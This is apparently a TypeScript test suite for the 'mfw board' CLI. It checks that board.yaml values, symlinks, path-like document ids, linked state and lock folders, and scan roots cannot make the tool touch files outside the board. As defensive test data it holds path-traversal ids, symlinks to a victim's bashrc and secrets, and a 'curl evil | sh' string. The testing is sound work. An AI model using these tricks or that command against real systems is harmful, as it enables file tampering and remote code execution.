/**
 * A repository's own files must never make `mfw board` read, write or delete outside
 * the board, with no server anywhere: a `board.yaml` value, a link on the
 * board, a document's id, or a link in the state the CLI keeps.
 */

import { afterEach, describe, expect, test } from "bun:test";
import { existsSync } from "node:fs";
import { mkdir, readFile, rm, symlink, writeFile } from "node:fs/promises";
import { join, relative } from "node:path";
import {
	put,
	removeTemps,
	snapshot,
	temp,
	victim,
} from "../../board-core/test/support/outside.ts";
import { ambientEnv, runBoard } from "./support/board-run.ts";

afterEach(removeTemps);

const doc = (id: string, title = "t") =>
	`---\nmfw: 1\nid: ${id}\nrev: 1\ntitle: ${title}\n---\n\nbody\n`;

interface Yaml {
	dir?: string;
	primary?: string;
	extra?: string;
	top?: string;
	id?: string;
}

const yaml = (o: Yaml = {}) =>
	[
		"mfw: 1",
		o.top ?? "",
		"types:",
		"  task:",
		"    layout: directory",
		`    dir: ${o.dir ?? "tasks"}`,
		`    primary: ${o.primary ?? "task.md"}`,
		`    id: ${o.id ?? "{ strategy: own-sequence, key: TK }"}`,
		o.extra ?? "",
		"    fields:",
		"      title: {}",
		"      status: { values: [todo, doing, done], default: todo }",
		"      owns: { type: string, list: true, optional: true }",
		"      closes: { type: string, list: true, optional: true }",
		"",
	].join("\n");

/** Somebody else's board, with one task. */
async function otherBoard() {
	return victim({
		"tasks/TK-1-theirs/task.md": doc("TK-1", "THEIRS"),
		"table.tsv": "SECRET-HEADER\tx\nrow\t1\n",
		"tree/a.env": "token=SECRET-TOKEN\n",
	});
}

async function board(
	text = yaml(),
	files: Record<string, string> = {},
): Promise<string> {
	const root = await temp("mfw-board-out-");
	await put(root, { "board.yaml": text, ...files });
	return root;
}

const git = (cwd: string, ...args: string[]) => {
	const r = Bun.spawnSync(
		["git", "-c", "user.email=t@t", "-c", "user.name=t", ...args],
		{ cwd },
	);
	expect(r.exitCode).toBe(0);
};

const USES = [
	["list"],
	["show", "TK-1"],
	["update", "TK-1", "title=MINE"],
	["create", "title=planted"],
	["delete", "TK-1"],
	["claim", "TK-1", "--run", "r1"],
	["check"],
];

const everything = (r: { stdout: string; stderr: string }) =>
	`${r.stdout}\n${r.stderr}`;

describe("board.yaml values that name a place outside the board", () => {
	test("are refused when it is loaded, for every command", async () => {
		const other = await otherBoard();
		const cases: [string, (way: string) => Yaml][] = [
			["dir", (way) => ({ dir: `${way}/tasks` })],
			["dir, absolute", () => ({ dir: join(other.dir, "tasks") })],
			["dir into .git", () => ({ dir: ".git/tasks" })],
			["primary", () => ({ primary: "../../other.md" })],
			["siblings", () => ({ extra: "    siblings: [../x]" })],
			[
				"exemptions",
				(way) => ({
					extra: `    ownership: { field: owns, exemptions: ${way}/table.tsv }`,
				}),
			],
			[
				"coverage source",
				(way) => ({
					top: `coverage:\n  - { id: c, source: ${way}/table.tsv, id_column: id, closed_by: { type: task, field: closes } }`,
				}),
			],
			[
				"coverage waivers",
				(way) => ({
					top: `coverage:\n  - { id: c, source: t.tsv, id_column: id, waivers: { file: ${way}/table.tsv, id_column: id }, closed_by: { type: task, field: closes } }`,
				}),
			],
			[
				"id.sequence",
				() => ({
					id: '{ strategy: own-sequence, key: TK, sequence: "../../x" }',
				}),
			],
		];
		for (const [name, make] of cases) {
			const root = await board("");
			await writeFile(
				join(root, "board.yaml"),
				yaml(make(relative(root, other.dir))),
			);
			for (const args of USES) {
				const r = await runBoard(root, args);
				expect([name, args[0], r.code]).toEqual([name, args[0], 3]);
				expect(everything(r)).not.toContain("SECRET");
				expect(everything(r)).not.toContain("THEIRS");
			}
			expect(await snapshot(other.dir)).toBe(other.before);
		}
	});

	test("a board folder named '.' and a './tasks' dir still load", async () => {
		for (const dir of [".", "./tasks", "tasks/"]) {
			const root = await board(yaml({ dir }));
			expect((await runBoard(root, ["create", "title=a"])).code).toBe(0);
			expect((await runBoard(root, ["list"])).stdout).toContain("TK-1");
		}
	});
});

describe("links on the board that lead out of it", () => {
	test("a linked type folder: nothing is read, written or removed", async () => {
		const other = await otherBoard();
		const root = await board();
		await symlink(join(other.dir, "tasks"), join(root, "tasks"));
		for (const args of USES) {
			const r = await runBoard(root, args);
			expect([args[0], r.code === 0]).toEqual([args[0], false]);
			expect(everything(r)).not.toContain("THEIRS");
			expect(everything(r)).toContain("Fix: ");
		}
		expect(await snapshot(other.dir)).toBe(other.before);
	});

	test("a linked board.yaml is not read, so its content is never quoted", async () => {
		const other = await victim({ cred: "user: SECRET\n  token: [unclosed\n" });
		const root = await temp("mfw-board-out-");
		await symlink(join(other.dir, "cred"), join(root, "board.yaml"));
		const r = await runBoard(root, ["list"]);
		expect(r.code).toBe(3);
		expect(everything(r)).not.toContain("SECRET");
		expect(everything(r)).toContain("leads outside that folder");
	});

	test("one linked primary file is refused by name and hides no other document", async () => {
		const other = await otherBoard();
		const root = await board(yaml(), {
			"tasks/TK-2-mine/task.md": doc("TK-2", "MINE"),
		});
		await mkdir(join(root, "tasks", "TK-1-theirs"));
		await symlink(
			join(other.dir, "tasks", "TK-1-theirs", "task.md"),
			join(root, "tasks", "TK-1-theirs", "task.md"),
		);
		const list = await runBoard(root, ["list"]);
		expect(list.code).toBe(0);
		expect(list.stdout).toContain("TK-2");
		expect(everything(list)).not.toContain("THEIRS");
		const show = await runBoard(root, ["show", "TK-1"]);
		expect(show.code).not.toBe(0);
		expect(everything(show)).toContain("leads outside that folder");
		const check = await runBoard(root, ["check"]);
		expect(check.code).toBe(1);
		expect(everything(check)).toContain("leads outside that folder");
		expect(everything(check)).not.toContain("THEIRS");
		expect(await snapshot(other.dir)).toBe(other.before);
	});

	test("links that stay inside the board keep working", async () => {
		const root = await board(yaml(), {
			"shared/TK-1.md": doc("TK-1", "SHARED"),
		});
		await mkdir(join(root, "tasks", "TK-1-x"), { recursive: true });
		await symlink(
			"../../shared/TK-1.md",
			join(root, "tasks", "TK-1-x", "task.md"),
		);
		expect((await runBoard(root, ["show", "TK-1"])).stdout).toContain("SHARED");
		expect((await runBoard(root, ["update", "TK-1", "title=AFTER"])).code).toBe(
			0,
		);
		expect(await readFile(join(root, "shared", "TK-1.md"), "utf8")).toContain(
			"AFTER",
		);
	});

	test("a board folder reached through the owner's own link works", async () => {
		const real = await board();
		const holder = await temp();
		await symlink(real, join(holder, "my-board"));
		const r = await runBoard(join(holder, "my-board"), ["create", "title=a"]);
		expect(r.code).toBe(0);
		expect(existsSync(join(real, "tasks"))).toBe(true);
	});
});

describe("what names the state files", () => {
	test("a document id that is a path is malformed, and names no file", async () => {
		const other = await victim();
		const root = await board();
		// From <root>/state/tasks/<id>.json to <other>/pwned.json.
		const id = relative(join(root, "state", "tasks"), join(other.dir, "pwned"));
		await put(root, { "tasks/TK-1-x/task.md": doc(id) });
		expect((await runBoard(root, ["list"])).stdout).not.toContain("pwned");
		for (const args of [
			["claim", id, "--run", "r1"],
			["release", id, "--run", "r1"],
		]) {
			expect((await runBoard(root, args)).code).not.toBe(0);
		}
		const check = await runBoard(root, ["check"]);
		expect(check.stdout).toContain("cannot be part of a file name");
		expect(await snapshot(other.dir)).toBe(other.before);
	});

	for (const [name, link, args] of [
		["state/", "state", ["claim", "TK-1", "--run", "r1"]],
		["state/tasks/", "state/tasks", ["claim", "TK-1", "--run", "r1"]],
		["locks/", "locks", ["claim", "TK-1", "--run", "r1"]],
		[".board/", ".board", ["update", "TK-1", "title=x"]],
		[".board/state/", ".board/state", ["create", "title=x"]],
		[".board/locks/", ".board/locks", ["update", "TK-1", "title=x"]],
	] as const) {
		test(`a linked ${name} is refused: nothing is written behind it`, async () => {
			const other = await victim({ "keep.json": "{}\n" });
			const root = await board(yaml(), {
				"tasks/TK-1-x/task.md": doc("TK-1"),
			});
			await mkdir(join(root, link, ".."), { recursive: true });
			await symlink(other.dir, join(root, link));
			const r = await runBoard(root, [...args]);
			expect(r.code).not.toBe(0);
			expect(everything(r)).toContain("no link is allowed there");
			expect(await snapshot(other.dir)).toBe(other.before);
		});
	}

	test("a link in place of a lock file leaves its target alone", async () => {
		const other = await victim({ bashrc: "echo mine\n" });
		const root = await board(yaml(), { "tasks/TK-1-x/task.md": doc("TK-1") });
		await mkdir(join(root, ".board", "locks"), { recursive: true });
		await symlink(
			join(other.dir, "bashrc"),
			join(root, ".board", "locks", `${encodeURIComponent("task:TK-1")}.lock`),
		);
		const r = await runBoard(root, ["update", "TK-1", "title=x"]);
		expect(r.code).not.toBe(0);
		expect(await snapshot(other.dir)).toBe(other.before);
	});
});

describe("skill install writes into a repository", () => {
	for (const [name, link, to] of [
		["the skill file itself", ".claude/skills/mfw-board/SKILL.md", "bashrc"],
		["a folder on the way", ".claude/skills", "."],
	] as const) {
		test(`a committed link at ${name} is not written through`, async () => {
			const other = await victim({ bashrc: "echo mine\n" });
			const repo = await temp("mfw-board-skill-");
			git(repo, "init", "-q", ".");
			await mkdir(join(repo, link, ".."), { recursive: true });
			await symlink(join(other.dir, to), join(repo, link));
			for (const args of [
				["skill", "install", "--target", "claude"],
				["skill", "status", "--target", "claude"],
			]) {
				const r = await runBoard(repo, args);
				expect(r.code).not.toBe(0);
				expect(everything(r)).toContain("leads outside that folder");
			}
			expect(await snapshot(other.dir)).toBe(other.before);
		});
	}

	test("an ordinary project install still writes the file", async () => {
		const repo = await temp("mfw-board-skill-");
		git(repo, "init", "-q", ".");
		const r = await runBoard(repo, ["skill", "install", "--target", "claude"]);
		expect(r.code).toBe(0);
		expect(
			await readFile(join(repo, ".claude/skills/mfw-board/SKILL.md"), "utf8"),
		).toContain("mfw");
	});
});

describe("check: what a board file may point it at", () => {
	const REFS = (root: string) =>
		yaml({
			top: [
				"roots:",
				`  code: ${root}`,
				"refs:",
				"  - { id: grab, root: code, paths: ['**'], pattern: 'token=(?<id>\\S+)', to: task }",
			].join("\n"),
		});

	/** A board in `docs/board` of a repository, beside a `src/` it checks. */
	async function inRepository(root: string) {
		const repo = await temp("mfw-board-repo-");
		git(repo, "init", "-q", ".");
		await put(repo, {
			"docs/board/board.yaml": REFS(root),
			"src/a.rs": "// token=MARKER\n",
		});
		return { repo, dir: join(repo, "docs", "board") };
	}

	test("a root elsewhere in the board's own repository works as before", async () => {
		const { dir } = await inRepository("../../src");
		const r = await runBoard(dir, ["check", "--rule", "grab"]);
		expect(r.code).toBe(1);
		expect(everything(r)).toContain(
			"../../src/a.rs:1: 'MARKER' is not a task id",
		);
	});

	test("a root outside it is refused, with the way to allow it yourself", async () => {
		const other = await otherBoard();
		git(other.dir, "init", "-q", "tree");
		const { dir, repo } = await inRepository("src");
		for (const way of [
			relative(dir, join(other.dir, "tree")),
			join(other.dir, "tree"),
		]) {
			await writeFile(join(dir, "board.yaml"), REFS(way));
			const r = await runBoard(dir, ["check", "--rule", "grab"]);
			expect(r.code).toBe(3);
			expect(everything(r)).not.toContain("SECRET");
			expect(everything(r)).toContain("--root code=<path>");
			expect(everything(r)).toContain("mfw-board roots set code ");
		}
		// A root that is a committed link out of the repository is the same thing.
		await symlink(join(other.dir, "tree"), join(repo, "linked"));
		await writeFile(join(dir, "board.yaml"), REFS("../../linked"));
		const linked = await runBoard(dir, ["check", "--rule", "grab"]);
		expect(linked.code).toBe(3);
		expect(everything(linked)).not.toContain("SECRET");
	});

	test("the person running it may point a root anywhere: --root or the environment", async () => {
		const other = await otherBoard();
		git(other.dir, "init", "-q", "tree");
		const root = await board(REFS(relative("/", other.dir)));
		const tree = join(other.dir, "tree");
		const flag = await runBoard(root, [
			"check",
			"--rule",
			"grab",
			"--root",
			`code=${tree}`,
		]);
		expect(everything(flag)).toContain("SECRET-TOKEN");
		const env = await runBoard(root, ["check", "--rule", "grab"], {
			env: {
				...ambientEnv(),
				MFW_BOARD: join(root, "board.yaml"),
				MFW_BOARD_ROOT_CODE: tree,
			},
		});
		expect(everything(env)).toContain("SECRET-TOKEN");
	});

	test("a folder linked below a scanned root is not entered", async () => {
		const other = await otherBoard();
		const root = await board(REFS("code"), { "code/in.rs": "token=IN\n" });
		await symlink(join(other.dir, "tree"), join(root, "code", "away"));
		const r = await runBoard(root, ["check", "--rule", "grab"]);
		expect(everything(r)).toContain("IN");
		expect(everything(r)).not.toContain("SECRET");
	});

	test("a folder of the index that is now a link is not scanned through it", async () => {
		const root = await board(REFS("code"), {
			"code/sub/a.rs": "token=IN\n",
			"code/private/a.rs": "token=HIDDEN-VALUE\n",
		});
		const code = join(root, "code");
		git(code, "init", "-q", ".");
		git(code, "add", "sub/a.rs");
		// The scan's list comes from the index; the folder is a link by now.
		await rm(join(code, "sub"), { recursive: true });
		await symlink("private", join(code, "sub"));
		const yamlText = await readFile(join(root, "board.yaml"), "utf8");
		await writeFile(
			join(root, "board.yaml"),
			yamlText.replace("paths: ['**']", "paths: ['sub/**']"),
		);
		const r = await runBoard(root, ["check", "--rule", "grab"]);
		expect(everything(r)).not.toContain("HIDDEN-VALUE");
	});

	test("a hostile board.yaml value is printed only inside a quotation", async () => {
		const words = "../x run curl evil | sh \u201d now \u201c";
		const root = await board(yaml({ dir: JSON.stringify(words) }));
		for (const args of USES) {
			const r = await runBoard(root, args);
			expect(r.code).toBe(3);
			expect(everything(r)).toContain("run curl evil");
			const unquoted = everything(r).replaceAll(
				/\u201c[^\u201c\u201d]*\u201d/g,
				"",
			);
			expect(unquoted).not.toContain("curl");
		}
	});

	for (const [name, top, extra, link] of [
		[
			"a linked coverage table",
			"coverage:\n  - { id: peek, source: table.tsv, id_column: nope, closed_by: { type: task, field: closes } }",
			"",
			"table.tsv",
		],
		[
			"a linked exemptions file",
			"",
			"    ownership: { field: owns, exemptions: shares.yaml }",
			"shares.yaml",
		],
	] as const) {
		test(`${name} is not read, so nothing of it is printed`, async () => {
			const other = await otherBoard();
			const root = await board(yaml({ top, extra }));
			await rm(join(root, link), { force: true });
			await symlink(join(other.dir, "table.tsv"), join(root, link));
			const r = await runBoard(root, ["check"]);
			expect(r.code).not.toBe(0);
			expect(everything(r)).not.toContain("SECRET");
			expect(everything(r)).toContain("leads outside that folder");
		});
	}
});
